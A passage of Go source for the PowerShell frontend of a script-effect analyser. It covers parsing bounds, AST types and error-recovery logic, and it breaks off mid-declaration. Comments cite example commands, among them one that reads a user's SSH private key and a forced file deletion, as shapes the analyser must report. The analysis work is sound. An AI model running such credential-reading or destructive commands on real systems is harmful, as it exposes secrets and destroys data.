// Package ps is the PowerShell frontend of the effect IR.
//
// It has exactly two responsibilities:
//
//   - Parse turns PowerShell source text into a faithful, position-preserving
//     normalized AST, using the pure-Go tree-sitter runtime gotreesitter and
//     its embedded PowerShell grammar, under a hard wall-clock budget; and
//   - Lower (see lower.go) folds that AST into the frontend-agnostic effect IR
//     (github.com/v0lka/flowsh/engine), consulting the PowerShell alias and
//     cmdlet tables (see aliases.go) — not the bash knowledge base.
//
// A frontend may fail to understand its input. Where it cannot — an unknown
// construct, a parser timeout, an internal panic — it must degrade to the top
// element ⊤ rather than guess or crash. Parse therefore never panics and never
// returns a Go error: every failure is folded into the returned Program as
// Top=true with a human-readable Reason, so that Lower emits ⊤ (CodeExec) and
// nothing else.
//
// A timed-out parse is abandoned, not stopped: the goroutine running it is left
// to observe the cancellation flag at its next poll and exit, which on the
// grammar's super-linear paths can take seconds. The process-wide
// abandoned-parse ledger (ADR-0024) bounds how many such goroutines may be
// outstanding at once; while three abandoned parses are outstanding,
// ParseTimeout degrades to ⊤ without starting another. The ledger is silent:
// it writes no log and keeps no source text, and its only observable output is
// the ⊤ reason of a refused parse.
//
// Dependency direction is one-way: this package is a frontend and may import
// the frontend-agnostic core (github.com/v0lka/flowsh/engine), never the other
// way around. It does not import the bash frontend or the binder: PowerShell
// resolution has its own alias table and its own cmdlet→effect mapping.
package ps

import (
	"encoding/json"
	"fmt"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/odvcencio/gotreesitter"
	"github.com/odvcencio/gotreesitter/grammars"

	"github.com/v0lka/flowsh/engine"
)

// DefaultTimeoutMicros bounds a single parse in an ordinary build. The task
// budgets hundreds of milliseconds for the whole analysis, so 250 ms per source
// is generous while still stopping a pathological input at the top element ⊤.
//
// Parse applies this budget in ordinary builds only: under the race detector a
// wall-clock budget is not meaningful and would make the result depend on host
// load, so Parse disables it there (see budget_race.go). ParseTimeout takes an
// explicit budget in every build, so callers that want to pin one still can.
const DefaultTimeoutMicros uint64 = 250_000

// Structural bounds on a source handed to the PowerShell parser.
//
// The wall-clock budget alone is not an effective bound for this parser: the
// generated PowerShell grammar costs *super-linearly* in two source shapes, and
// the deadline is polled only on the parse loop's own schedule, so a recursive
// tree-building path can run for seconds before the next poll notices it
// (measured on an idle host: 8 KB of `(`-nesting 4.9 s, a 16 KB
// `1+1+…` expression 2.0 s, a 32 KB `$a.a.a…` member chain 7.0 s, all reported
// as *parsed*, never as ⊤). Termination was therefore guaranteed only by the
// parser's own node/iteration limits, which are generous enough to be a
// denial-of-service window — a 32 KB source could hold the guard for a minute.
//
// These bounds decide the same question *deterministically*, before the parser
// runs, and degrade to ⊤ when a source is outside them. Each one is calibrated
// against the measurements above, so the worst case inside the bounds stays far
// below DefaultTimeoutMicros:
//
//   - nesting depth: the parse and the CST walk recurse once per level and cost
//     O(depth²) — 256 levels ≈ 25 ms, 4000 levels ≈ 4.9 s;
//   - longest physical line: the super-linear shapes above were all single
//     token-dense lines — 4 KiB ≈ 60 ms, 32 KiB ≈ 7 s;
//   - total size: the linear term — 64 KiB ≈ 60 ms for ordinary source, and it
//     caps how many nested runs one source can carry.
//
// A source outside the bounds is not "too big to be analysed precisely" in the
// sense of ADR-0006: it is a shape the analyser refuses by construction, and
// the refusal is the sound outcome (⊤, never a narrower report). Ordinary
// PowerShell — cmdlets, pipelines, script blocks, hashtables — is orders of
// magnitude inside the bounds; the corpus and the knowledge base are far below
// them.
const (
	// maxSourceBytes bounds the analysed source length.
	maxSourceBytes = 64 * 1024
	// maxSourceLine bounds one physical line of the source.
	maxSourceLine = 4 * 1024
	// maxNestingDepth bounds bracket nesting (`(`, `[`, `{`) of the source.
	maxNestingDepth = 256
)

// sourceShapeTooComplex reports why src is outside the structural bounds above,
// or "" when it is analysable. The check is a single linear scan over the bytes:
// no parsing, no allocation, no I/O, so it cannot itself be a denial-of-service
// vector. Brackets are counted everywhere in the source, including inside quotes
// and comments, because the parser sees them too and because counting a bracket
// the compiler would treat as text can only widen the nesting estimate — the
// direction that degrades to ⊤ instead of under-reporting.
func sourceShapeTooComplex(src string) string {
	if len(src) > maxSourceBytes {
		return fmt.Sprintf("source is %d bytes, above the %d-byte analysis bound", len(src), maxSourceBytes)
	}
	depth, line := 0, 0
	for i := 0; i < len(src); i++ {
		c := src[i]
		if c == '\n' {
			line = 0
		} else if line++; line > maxSourceLine {
			return fmt.Sprintf("a source line is longer than the %d-byte analysis bound", maxSourceLine)
		}
		switch c {
		case '(', '[', '{':
			if depth++; depth > maxNestingDepth {
				return fmt.Sprintf("source nests brackets deeper than the %d-level analysis bound", maxNestingDepth)
			}
		case ')', ']', '}':
			if depth > 0 {
				depth--
			}
		}
	}
	return ""
}

// ===========================================================================
// Positions
// ===========================================================================

// Pos is a source position within a parsed program: a 1-based line and column
// (counted in bytes) plus a 0-based byte offset. The zero Pos means "no
// position".
type Pos struct {
	Line   int `json:"line"`
	Col    int `json:"col"`
	Offset int `json:"offset"`
}

// IsZero reports whether p is the zero position.
func (p Pos) IsZero() bool { return p == Pos{} }

// String renders the position as "line:col".
func (p Pos) String() string {
	if p.IsZero() {
		return "-"
	}
	return fmt.Sprintf("%d:%d", p.Line, p.Col)
}

// ===========================================================================
// The normalized AST
// ===========================================================================

// Word is a normalized PowerShell argument or name word. Text is the raw source
// text; Literal is true when the text is fully known at analysis time (no
// variable reference or escape). EnvName/VarName are set when the word is
// exactly an environment reference ($env:NAME) or a plain variable ($NAME);
// Splat marks @NAME splatting.
type Word struct {
	Pos     Pos    `json:"pos"`
	Text    string `json:"text"`
	Literal bool   `json:"literal"`
	EnvName string `json:"envName,omitempty"`
	VarName string `json:"varName,omitempty"`
	Splat   bool   `json:"splat,omitempty"`
}

// Param is a named parameter such as -Recurse (Name keeps the leading dash).
type Param struct {
	Pos  Pos    `json:"pos"`
	Name string `json:"name"`
}

// Bare returns the parameter name without its leading dash.
func (p *Param) Bare() string {
	if p == nil {
		return ""
	}
	return strings.TrimPrefix(p.Name, "-")
}

// Binding is a named parameter together with the value token that followed it.
type Binding struct {
	Param *Param `json:"param"`
	Value *Word  `json:"value"`
}

// Redirect is an I/O redirection (> file, >> file). Op is the operator text.
type Redirect struct {
	Pos  Pos    `json:"pos"`
	Op   string `json:"op"`
	Word *Word  `json:"word,omitempty"`
}

// Command is a normalized simple command: its name, its named parameters, its
// positional operands, the bindings that pair a parameter with its value, and
// its redirections. ComputedName marks a name that is not statically known
// (& $cmd); CallOperator/DotSource mark the invocation operators & and .
type Command struct {
	Pos          Pos         `json:"pos"`
	Text         string      `json:"text"`
	Name         string      `json:"name"`
	NameWord     *Word       `json:"nameWord,omitempty"`
	ComputedName bool        `json:"computedName,omitempty"`
	CallOperator bool        `json:"callOperator,omitempty"`
	DotSource    bool        `json:"dotSource,omitempty"`
	Params       []*Param    `json:"params,omitempty"`
	Args         []*Word     `json:"args,omitempty"`
	Bindings     []*Binding  `json:"bindings,omitempty"`
	Redirs       []*Redirect `json:"redirs,omitempty"`
	// ArrayComma marks a command whose argument list uses PowerShell's
	// comma-separated array syntax (a,b). The grammar cannot split such a list
	// into elements, so the operands cannot be bounded and the command lowers
	// to ⊤ rather than to a garbled target set.
	ArrayComma bool `json:"arrayComma,omitempty"`
	// bunArgs is non-nil only for a complete literal argv, before cmdlet binding.
	bunArgs []string
}

// HasParam reports whether the command carries the named parameter (bare, no
// dash, case-insensitive).
func (c *Command) HasParam(bare string) bool {
	if c == nil {
		return false
	}
	var prefix bool
	ambiguous := false
	for _, p := range c.Params {
		if p == nil {
			continue
		}
		got := p.Bare()
		if strings.EqualFold(got, bare) {
			return true
		}
		// PowerShell's "shortest unique prefix" rule: an abbreviation that
		// names exactly one parameter matches it (Finding 13). An exact match
		// always wins, and an ambiguous prefix matches nothing.
		if isParamPrefix(got, bare) {
			if prefix {
				ambiguous = true
			}
			prefix = true
		}
	}
	return prefix && !ambiguous
}

// ParamValue returns the value bound to the named parameter, or nil. The name
// may be an unambiguous prefix of the parameter's own name (`-FP` for
// -FilePath, `-ArgumentL` for -ArgumentList, `-ToS` for -ToSession), matching
// PowerShell's parameter-name abbreviation (Finding 13).
func (c *Command) ParamValue(bare string) *Word {
	if c == nil {
		return nil
	}
	var prefix *Word
	ambiguous := false
	for _, b := range c.Bindings {
		if b.Param == nil {
			continue
		}
		got := b.Param.Bare()
		if strings.EqualFold(got, bare) {
			return b.Value
		}
		if isParamPrefix(got, bare) {
			if prefix != nil {
				ambiguous = true
			}
			prefix = b.Value
		}
	}
	if ambiguous {
		return nil
	}
	return prefix
}

// isParamPrefix reports whether the bound parameter name got is a proper,
// case-insensitive abbreviation of the canonical name want (prefix, documented
// alias, or camel-case initialism). A bound name equal to the canonical name is
// not an abbreviation.
func isParamPrefix(got, want string) bool {
	return paramMatches(got, want) && !strings.EqualFold(got, want)
}

// Assign is a normalized assignment. Drive/Name describe the assignment target:
// "$env:FOO" → (Env, "FOO"), "$x" → (Variable, "x").
type Assign struct {
	Pos        Pos    `json:"pos"`
	TargetWord *Word  `json:"targetWord,omitempty"`
	Drive      string `json:"drive,omitempty"`
	Name       string `json:"name,omitempty"`
	Op         string `json:"op,omitempty"`
	Value      *Word  `json:"value,omitempty"`
	// Targets lists every variable the assignment writes ($a,$b = 1,2 has
	// two); the first entry mirrors TargetWord.
	Targets []*Word `json:"targets,omitempty"`
	// Invalidate lists the base variables of member/index assignment targets
	// ($o.Prop = v, $f[0] = v): a write through a member does not give the
	// base variable the member's value, so the base is invalidated instead of
	// bound — a later read then degrades to ⊤ rather than to a fabricated
	// literal. A subscript variable ($i in $a[$i]) is never a target.
	Invalidate []*Word `json:"invalidate,omitempty"`
	// RHS holds the statements of a command-bearing right-hand side
	// ($x = Get-Content f, $x = "a$(cmd)b"): they are lowered in place, before
	// the assignment binds its value, so their effects and provenance are
	// known at the moment $x is written. A nil RHS is a pure expression whose
	// knownness Value's text alone determines.
	RHS []*Stmt `json:"rhs,omitempty"`
	// Hash holds the parsed entries of a @{…} literal right-hand side
	// ($p = @{Path='x'; Force=$true}), so a later splat of the variable can
	// expand into parameter bindings.
	Hash *Hashtable `json:"hash,omitempty"`
}

// HEntry is one Name=Value entry of a hashtable literal.
type HEntry struct {
	Name  string `json:"name"`
	Value *Word  `json:"value,omitempty"`
}

// Hashtable is a parsed @{…} literal.
type Hashtable struct {
	Pos     Pos      `json:"pos"`
	Entries []HEntry `json:"entries,omitempty"`
}

// Kind classifies a normalized statement.
type Kind string

const (
	// KindCommand is a simple command invocation.
	KindCommand Kind = "command"
	// KindAssignment is a variable/environment assignment.
	KindAssignment Kind = "assignment"
	// KindTop is a construct that must be analysed as ⊤ (opaque code execution).
	KindTop Kind = "top"
	// KindIf is an if/elseif…else conditional.
	KindIf Kind = "if"
	// KindLoop is a foreach/for/while/do loop.
	KindLoop Kind = "loop"
	// KindTry is a try/catch…/finally statement.
	KindTry Kind = "try"
	// KindRedirect is a pipeline-level redirection whose pipeline carries no
	// command stage (`$x > f`, `(Get-Date) > f`): the statement lowers only its
	// redirections, which write (or read) the target file.
	KindRedirect Kind = "redirect"
	// KindNetEgress is a member download/upload call (WebClient.DownloadFile
	// and its siblings) on a receiver of unknown type: the transfer is stated
	// as its own NetEgress effect on top of the ⊤ the unknown receiver
	// degrades to, so a script that downloads is never under-reported.
	KindNetEgress Kind = "netEgress"
	// KindEnvRead is a bare expression statement whose value reads the
	// environment (`$env:NAME | iwr …`, `"$env:NAME" | …`, `$env:NAME > f`):
	// the expression is inert — it runs no code — but the environment read it
	// performs is an effect the pipeline consumes, so the statement carries the
	// names it reads instead of vanishing from the report (Finding 109).
	KindEnvRead Kind = "envread"
)

// Branch is one conditional arm of an if statement.
type Branch struct {
	Pos  Pos   `json:"pos"`
	Cond *Word `json:"cond,omitempty"`
	// Head holds the statements of the arm's condition pipeline. PowerShell
	// evaluates the condition before the body, so the commands in it run: an
	// `if (Remove-Item -Force C:\x) { }` deletes the file. They are lowered in
	// place, before the arm is decided.
	Head []*Stmt `json:"head,omitempty"`
	Body []*Stmt `json:"body"`
}

// IfStmt is an if/elseif…/else conditional. Arms holds the if and elseif arms
// in source order; Else is the else body.
type IfStmt struct {
	Pos  Pos      `json:"pos"`
	Arms []Branch `json:"arms,omitempty"`
	Else []*Stmt  `json:"else,omitempty"`
}

// LoopStmt is a foreach/for/while/do loop. Var/Iter describe a foreach header
// (the loop variable and the iterable source text); Cond is a while/do
// condition. The analysis runs the body once unless the iterable is a literal
// list or the condition is known-false.
type LoopStmt struct {
	Pos  Pos    `json:"pos"`
	Text string `json:"text"` // "foreach" | "for" | "while" | "do"
	Var  *Word  `json:"var,omitempty"`
	Iter *Word  `json:"iter,omitempty"`
	Cond *Word  `json:"cond,omitempty"`
	// Head holds the statements of the loop's header expression(s): a foreach
	// iterable, a while/do condition, a for initializer/condition/iterator.
	// PowerShell evaluates each header clause, so the commands in them are
	// lowered in place — they are not dead code.
	Head []*Stmt `json:"head,omitempty"`
	Body []*Stmt `json:"body"`
}

// TryStmt is a try/catch…/finally statement: the analysis lowers the body and
// the handlers as one conservative superset.
type TryStmt struct {
	Pos     Pos     `json:"pos"`
	Body    []*Stmt `json:"body"`
	Catch   []*Stmt `json:"catch,omitempty"`
	Finally []*Stmt `json:"finally,omitempty"`
}

// Stmt is a normalized statement.
type Stmt struct {
	Kind   Kind      `json:"kind"`
	Pos    Pos       `json:"pos"`
	Cmd    *Command  `json:"cmd,omitempty"`
	Assign *Assign   `json:"assign,omitempty"`
	If     *IfStmt   `json:"if,omitempty"`
	Loop   *LoopStmt `json:"loop,omitempty"`
	Try    *TryStmt  `json:"try,omitempty"`
	Reason string    `json:"reason,omitempty"` // KindTop only
	// Redirs carries the redirections of a pipeline that has no command stage
	// (KindRedirect), so `$x > f` still reports the file write.
	Redirs []*Redirect `json:"redirs,omitempty"`
	// EnvReads lists the environment variables a bare expression statement
	// reads (KindEnvRead): the names of the `$env:NAME` references its value
	// carries, reported as EnvRead effects by the lowerer.
	EnvReads []string `json:"envReads,omitempty"`
	// Pipe is the pipeline group id shared by the stages of one PowerShell
	// pipeline (0 when the statement is not part of a pipeline). The lowerer
	// uses it to establish the value flow between stages — a network fetch
	// piped into a code-execution sink is the download cradle.
	Pipe int `json:"pipe,omitempty"`
}

// Program is the normalized AST of a PowerShell source: its statements, plus
// the aliases and functions the source declares itself.
//
// When Top is true the source could not be parsed (timeout, internal error) and
// the analysis must assume the top element ⊤; statements are then empty and
// Reason explains why. Errors records that the tree contained ERROR/MISSING
// nodes but was still lowered best-effort.
type Program struct {
	File    string            `json:"file,omitempty"`
	Source  string            `json:"source"`
	Top     bool              `json:"top"`
	Reason  string            `json:"reason,omitempty"`
	ErrPos  *Pos              `json:"errPos,omitempty"`
	Errors  bool              `json:"errors,omitempty"`
	Stmts   []*Stmt           `json:"stmts"`
	Aliases map[string]string `json:"aliases,omitempty"`
	Funcs   map[string]bool   `json:"funcs,omitempty"`
	// FuncBodies holds the verbatim text of each defined function's body
	// (the program block under the function_statement — the header with
	// the function's own name is excluded), keyed like Funcs. Bodies stay
	// opaque at lowering (ADR-0014); the text is consulted only to surface
	// facts the walk cannot reach — a download primitive inside an opaque
	// body is reported as a transitive NetEgress when the function is
	// called.
	FuncBodies map[string]string `json:"-"`
}

// Validate reports whether the program is well-formed.
func (p *Program) Validate() error {
	if p == nil {
		return fmt.Errorf("ps: nil program")
	}
	if p.Top {
		if p.Reason == "" {
			return fmt.Errorf("ps: top program without a reason")
		}
		if len(p.Stmts) != 0 {
			return fmt.Errorf("ps: top program carries %d statements", len(p.Stmts))
		}
		return nil
	}
	for i, s := range p.Stmts {
		if s == nil {
			return fmt.Errorf("ps: stmts[%d]: nil statement", i)
		}
		if s.Kind == "" {
			return fmt.Errorf("ps: stmts[%d]: empty kind", i)
		}
		if s.Kind == KindCommand && s.Cmd == nil {
			return fmt.Errorf("ps: stmts[%d]: command without a command node", i)
		}
		if s.Kind == KindAssignment && s.Assign == nil {
			return fmt.Errorf("ps: stmts[%d]: assignment without an assignment node", i)
		}
	}
	return nil
}

// Encode validates the program and returns its canonical indented JSON.
func (p *Program) Encode() ([]byte, error) {
	if err := p.Validate(); err != nil {
		return nil, err
	}
	return json.MarshalIndent(p, "", "  ")
}

// ===========================================================================
// Parsing
// ===========================================================================

// Parse parses src under the default budget. name is used for diagnostics.
//
// Parse never panics and never returns a Go error: an unrecoverable failure is
// represented as the top element ⊤ (Program.Top with a Reason). Callers that
// must tell "parsed" from "unparseable" inspect Program.Top.
//
// The default budget is DefaultTimeoutMicros in an ordinary build; under the
// race detector it is disabled (parseBudgetMicros is 0), because a wall-clock
// budget is not a meaningful bound for a race-instrumented binary and letting
// it fire would make the result depend on host load rather than on the source.
// See budget_race.go / budget_norace.go.
func Parse(name, src string) *Program { return ParseTimeout(name, src, parseBudgetMicros) }

// ParseTimeout is Parse with an explicit per-parse budget in microseconds. A
// timeoutMicros of 0 disables the timeout (not recommended for untrusted
// input).
//
// A budgeted parse that trips its deadline is abandoned (see parseWithBudget)
// and counts on the abandoned-parse ledger; while maxAbandonedParses abandoned
// goroutines are still outstanding, ParseTimeout does not start another and
// answers ⊤ with a reason that names the ledger (ADR-0024). A parse that
// returns inside its budget never takes a slot, so the limit is invisible on
// an unloaded host: a refusal requires a host that has already failed to give
// three parses their budget. The refusal reason deliberately carries the same
// `µs budget` fragment as a timeout, because it is the same host-load artifact
// one step removed: the tests that tolerate a budget trip (internal/testutil,
// ADR-0019/ADR-0022) must tolerate it too.
func ParseTimeout(name, src string, timeoutMicros uint64) (prog *Program) {
	defer func() {
		if r := recover(); r != nil {
			prog = topProgram(name, src, Pos{}, fmt.Sprintf("internal parser panic: %v", r))
		}
	}()

	// Deterministic structural bounds first: they decide the pathological
	// shapes deterministically, without depending on how fast the host is (see
	// maxSourceBytes and sourceShapeTooComplex).
	if why := sourceShapeTooComplex(src); why != "" {
		return topProgram(name, src, Pos{}, why+": treating source as ⊤")
	}

	lang := grammars.PowershellLanguage()
	if lang == nil {
		return topProgram(name, src, Pos{}, "powershell grammar unavailable")
	}
	parser := newTreeSitterParser(lang)
	parser.SetTimeoutMicros(timeoutMicros)

	// The `.Where{ … }` operator shorthand is rewritten into the call form
	// the grammar models before parsing (normalizeSource, front/ps/normalize.go).
	// `.ForEach{ … }` is intentionally not normalized. pmap maps parsed positions back onto the
	// original bytes so every reported location addresses the script the user
	// wrote. prog.Source below stays the original text for the same reason.
	norm, pmap := normalizeSource(src)

	tree, stop, err := parseWithBudget(parser, []byte(norm), timeoutMicros)
	if stop != nil {
		if stop.timedOut {
			return topProgram(name, src, Pos{}, fmt.Sprintf("parse exceeded its %d µs budget: treating source as ⊤", timeoutMicros))
		}
		return topProgram(name, src, Pos{}, refusedParseReason(stop.abandoned))
	}
	if err != nil {
		return topProgram(name, src, Pos{}, err.Error())
	}
	if tree == nil || tree.RootNode() == nil {
		return topProgram(name, src, Pos{}, "parser returned no tree")
	}
	if tree.ParseStoppedEarly() {
		// A timeout the parser's own budget clock observed (rather than the
		// wall-clock wrapper in parseWithBudget) is the same exhausted budget,
		// so it carries the same canonical wording: the embedding determinism
		// gate classifies a ⊤ as a host-load trip by the "µs budget" fragment
		// (api/api_test.go, ADR-0019), and a differently-worded timeout would
		// be reported as a nondeterminism. Other stop reasons keep the generic
		// wording.
		if tree.ParseStopReason() == gotreesitter.ParseStopTimeout {
			return topProgram(name, src, Pos{}, fmt.Sprintf("parse exceeded its %d µs budget: treating source as ⊤", timeoutMicros))
		}
		return topProgram(name, src, Pos{}, fmt.Sprintf("parse stopped early (%s): treating source as ⊤", tree.ParseStopReason()))
	}

	root := tree.RootNode()
	prog = &Program{
		File:    name,
		Source:  src,
		Stmts:   []*Stmt{},
		Aliases: map[string]string{},
		Funcs:   map[string]bool{},
		Errors:  root.HasError() || root.HasErrorOrMissing(),
	}
	w := &walker{lang: lang, src: []byte(norm), prog: prog, pmap: pmap}
	w.walk(root)
	if len(prog.Aliases) == 0 {
		prog.Aliases = nil
	}
	if len(prog.Funcs) == 0 {
		prog.Funcs = nil
	}
	// An ERROR/MISSING node that sits *outside* every command is a fragment the
	// grammar could not attach to one: it means a command was truncated or a
	// pipeline stage dropped (a `$var\…` operand suffix, a swallowed stage).
	// Lowering the salvaged statements would report a silently narrower effect
	// set, so when the source recognised a command at all it degrades to ⊤. An
	// ERROR nested *inside* a command — its operand expression, or its element
	// list (the latter is repaired by the comma-array path) — is instead handled
	// best-effort, and a source with no command at all is not a miss and stays
	// an empty program.
	//
	// The one exception is the operand-tail ERROR (salvageableOperandTail): a
	// single surviving statement followed by the scattered tail of an unquoted
	// path argument (`chmod 755 $Destination/pwsh` — the shape pyenv-win's and
	// PowerShell's official installers use). The walker lowers it best-effort:
	// the surviving statement is reported and the tail degrades to an explicit
	// ⊤, so neither the statement's effects nor the un-bindable argument vanish,
	// and the whole script's remaining facts are not drowned in one ⊤.
	if e, boundary := statementLevelError(root, lang, w.src, false); e != nil {
		_, salvageable := salvageableOperandTail(e, lang, w.src)
		if !salvageable && (boundary || hasDescendantType(root, lang, "command_name")) {
			return topProgram(name, src, w.pos(e), "a command could not be parsed from the source")
		}
	}
	// A token the grammar could not attach to any statement is left as a
	// direct child of the program (`$x = $true ? 'a' : 'b'; Remove-Item …`
	// recovers the ternary as an assignment and drops the command node,
	// scattering its words at the top level). Lowering the salvaged statements
	// would silently drop that command, so the source degrades to ⊤.
	if n := strayTopLevelNode(root, lang, w.src); n != nil {
		return topProgram(name, src, w.pos(n), "a statement could not be attached to the program")
	}
	return prog
}

// topLevelNodeTypes are the node types that may legitimately sit directly under
// the program node: the statement container, a pipeline the grammar attached
// at the top, the definition statements, comments and empty statements.
var topLevelNodeTypes = map[string]bool{
	"statement_list": true, "pipeline": true, "pipeline_chain": true,
	"function_statement": true, "class_statement": true, "enum_statement": true,
	"trap_statement": true, "param_block": true, "configuration_statement": true,
	"using_statement": true, "comment": true, "empty_statement": true,
	"ERROR": true,
}

// strayTopLevelNode returns the first direct child of the program root that is
// a stray parameter token: one the grammar could not attach to any statement,
// spelled like a parameter (`-Recurse`, the `-` of a split `Remove-Item`). The
// grammar's recovery of an unparseable expression statement drops a following
// command node entirely and scatters its words at the top level
// (`$x = $true ? 'a' : 'b'; Remove-Item …`), and a stray parameter is the
// signature of that dropped command (Finding 107). A mere operand tail left
// over from a one-line path ERROR (`Get-Content $env:USERPROFILE\.ssh\id_rsa`
// scatters `\id_rsa`) carries no parameter and stays best-effort, as the
// recovery path intends.
func strayTopLevelNode(root *gotreesitter.Node, lang *gotreesitter.Language, src []byte) *gotreesitter.Node {
	if root == nil {
		return nil
	}
	for i := 0; i < root.ChildCount(); i++ {
		ch := root.Child(i)
		if ch == nil {
			continue
		}
		if ch.IsNamed() && topLevelNodeTypes[ch.Type(lang)] {
			continue
		}
		text := strings.TrimSpace(ch.Text(src))
		if text == "" || !strings.HasPrefix(text, "-") {
			continue
		}
		// `-` alone is the separator of a split cmdlet name (Remove-Item →
		// Remove, -, Item); `-Name`/`-f` are parameter spellings. Both mean a
		// command was dropped.
		return ch
	}
	return nil
}

// statementLevelError returns the first ERROR (or MISSING) node the source
// cannot be lowered soundly from, or nil, together with whether that node
// spans a statement or pipeline boundary. Such a node is a fragment the
// grammar could not attach to a command — a truncated operand suffix or a
// dropped pipeline stage — so the source it belongs to must degrade to ⊤ rather
// than be lowered from its salvaged prefix.
//
// Descent into a command stops at an ERROR that stays on one line: an ERROR
// inside a command is repaired best-effort (in its operand) or by the
// comma-array path (in its element list), and must not escalate the whole
// source to ⊤. An ERROR *inside* a command that spans a statement or pipeline
// boundary is different: the grammar has swallowed a following statement or
// stage into it (a `$var\suffix` operand makes that usual), so the destructive
// command it absorbed would be silently dropped — such an ERROR is
// statement-level too.
//
// The boundary flag matters for the caller's "was there a command at all"
// gate: a command the ERROR swallowed has no command_name node left to find
// (`$x = $true ? 'a' : 'b'; Remove-Item …` parses the ternary and everything
// after it into one ERROR), so an ERROR that spans a boundary is ⊤ whether or
// not a command_name survived elsewhere (Finding 107). Only an ERROR that
// stays inside one line still relies on a command_name being present.
func statementLevelError(n *gotreesitter.Node, lang *gotreesitter.Language, src []byte, inCommand bool) (*gotreesitter.Node, bool) {
	if n == nil {
		return nil, false
	}
	if n.Type(lang) == "command" {
		inCommand = true
	}
	for i := 0; i < n.ChildCount(); i++ {
		ch := n.Child(i)
		if ch == nil {
			continue
		}
		if ch.Type(lang) == "ERROR" || ch.IsMissing() {
			// A recovery marker the grammar left empty (a bare newline it
			// could not attach, the tail of a scattered operand) carries no
			// content that lowering could silently drop, so it is not an
			// error this gate may escalate on. A MISSING token is different,
			// and is not skipped even though it too is empty-text: it marks
			// real syntax the source does not contain, and the construct the
			// grammar recovered around swallows following statements (a
			// missing `}` makes the function body opaque and unbounded, so
			// the walker never descends into it and no un-lowered fragment
			// surfaces beside it) — the relaxation's compensation does not
			// reach it. Incomplete syntax degrades to the whole-program ⊤,
			// the escalation every incomplete shape had before recovery
			// existed: a parse failure is never reported as a clean result.
			if !ch.IsMissing() && strings.TrimSpace(ch.Text(src)) == "" {
				continue
			}
			boundary := spansStatementBoundary(ch.Text(src))
			if !inCommand || boundary {
				return ch, boundary
			}
		}
	}
	for i := 0; i < n.ChildCount(); i++ {
		if e, boundary := statementLevelError(n.Child(i), lang, src, inCommand); e != nil {
			return e, boundary
		}
	}
	return nil, false
}

// spansStatementBoundary reports whether an ERROR node's text spans a statement
// or pipeline boundary (a newline, `;` or `|`). The node's own trailing
// whitespace run is not a boundary: every statement's last line ends in a
// newline, so a one-statement ERROR would otherwise always read as
// boundary-crossing and the recovery paths below would be dead for real
// script files (which end in a newline), while staying alive for the
// newline-less literals the unit tests pin.
func spansStatementBoundary(text string) bool {
	return strings.ContainsAny(strings.TrimRight(text, " \t\r\n"), "\n;|")
}

// tailStatementTypes are the node types that count as the surviving statement
// of an operand-tail ERROR: the statement the grammar did attach before the
// un-attachable path tail.
var tailStatementTypes = map[string]bool{
	"pipeline":              true,
	"pipeline_chain":        true,
	"command":               true,
	"assignment_expression": true,
	"if_statement":          true,
	"try_statement":         true,
	"foreach_statement":     true,
	"for_statement":         true,
	"while_statement":       true,
	"do_statement":          true,
}

// tailJunkTypes are the node types that may sit next to the surviving
// statement inside an operand-tail ERROR: the path separators the grammar
// could not attach (`/`, `.`), the bare words that follow them, argument
// separators, and a trailing whitespace-only recovery node. A backslash tail
// is deliberately absent: a `\suffix` operand (the `$env:TEMP\abc` class)
// truncates the command's target in the file-system namespace the grammar
// partially models, and the established doctrine for that class is a hard ⊤
// (TestWholeErrorIsTop, TestNestedErrorIsTop), not a salvage.
var tailJunkTypes = map[string]bool{
	"/":                    true,
	".":                    true,
	"simple_name":          true,
	"command_argument_sep": true,
	"ERROR":                true,
}

// salvageableOperandTail reports whether e is the operand-tail ERROR the
// recovery path exists for: exactly one surviving statement — the command or
// pipeline the grammar did attach — plus the scattered tail of an unquoted
// path argument with forward-slash or dotted separators (`chmod 755
// $Destination/pwsh`, the shape pyenv-win's installer uses) the grammar could
// not bind to it. The tail carries no parameter spelling (`-f` would mean a
// dropped command signature, Finding 107), no statement separator, no
// backslash segment (the `\suffix` class stays a hard ⊤, see tailJunkTypes),
// and no content beyond separators and bare words, so it cannot hide a
// statement or a pipeline stage; lowering the surviving statement with an
// explicit ⊤ for the tail is sound. It returns the tail's text for the
// degradation note, and reports whether the surviving statement's node may be
// walked.
func salvageableOperandTail(e *gotreesitter.Node, lang *gotreesitter.Language, src []byte) (string, bool) {
	if e == nil || e.Type(lang) != "ERROR" {
		return "", false
	}
	stmtAt := -1
	var tail []string
	for i := 0; i < e.ChildCount(); i++ {
		ch := e.Child(i)
		if ch == nil {
			continue
		}
		t := ch.Type(lang)
		if stmtAt == -1 && tailStatementTypes[t] {
			stmtAt = i
			continue
		}
		if !tailJunkTypes[t] {
			return "", false
		}
		text := strings.TrimSpace(ch.Text(src))
		if text == "" {
			continue
		}
		if t == "ERROR" {
			// A nested ERROR is only acceptable as pure whitespace: anything
			// else is content the grammar could not place, which the salvage
			// must not guess at.
			return "", false
		}
		if strings.HasPrefix(text, "-") {
			// A stray parameter is the signature of a dropped command.
			return "", false
		}
		tail = append(tail, text)
	}
	if stmtAt == -1 {
		return "", false
	}
	return strings.Join(tail, " "), true
}

// tailSurvivingStatement returns the surviving statement child of an
// operand-tail ERROR, or nil.
func tailSurvivingStatement(e *gotreesitter.Node, lang *gotreesitter.Language) *gotreesitter.Node {
	for i := 0; i < e.ChildCount(); i++ {
		ch := e.Child(i)
		if ch != nil && tailStatementTypes[ch.Type(lang)] {
			return ch
		}
	}
	return nil
}

// hasDescendantType reports whether n or any of its descendants has the given
// node type.
func hasDescendantType(n *gotreesitter.Node, lang *gotreesitter.Language, typ string) bool {
	if n == nil {
		return false
	}
	if n.Type(lang) == typ {
		return true
	}
	for i := 0; i < n.ChildCount(); i++ {
		if hasDescendantType(n.Child(i), lang, typ) {
			return true
		}
	}
	return false
}

// topProgram builds the ⊤ program: no statements, Top set, and a reason.
func topProgram(name, src string, errPos Pos, reason string) *Program {
	p := &Program{File: name, Source: src, Top: true, Reason: reason, Stmts: []*Stmt{}}
	if !errPos.IsZero() {
		ep := errPos
		p.ErrPos = &ep
	}
	return p
}

// ===========================================================================
// Parser seam
// ===========================================================================

// treeSitterParser is the slice of *gotreesitter.Parser the budgeted parse
// path drives: ParseTimeout builds one through newTreeSitterParser and
// parseWithBudget runs it. It exists so a test can substitute a parser whose
// Parse never returns (TestAbandonedParseLedgerRefusesFourthParse): the real
// parser's abandoned goroutines stop at their next cancellation poll, which is
// far too soon to show that the ledger refuses to start a fourth one.
type treeSitterParser interface {
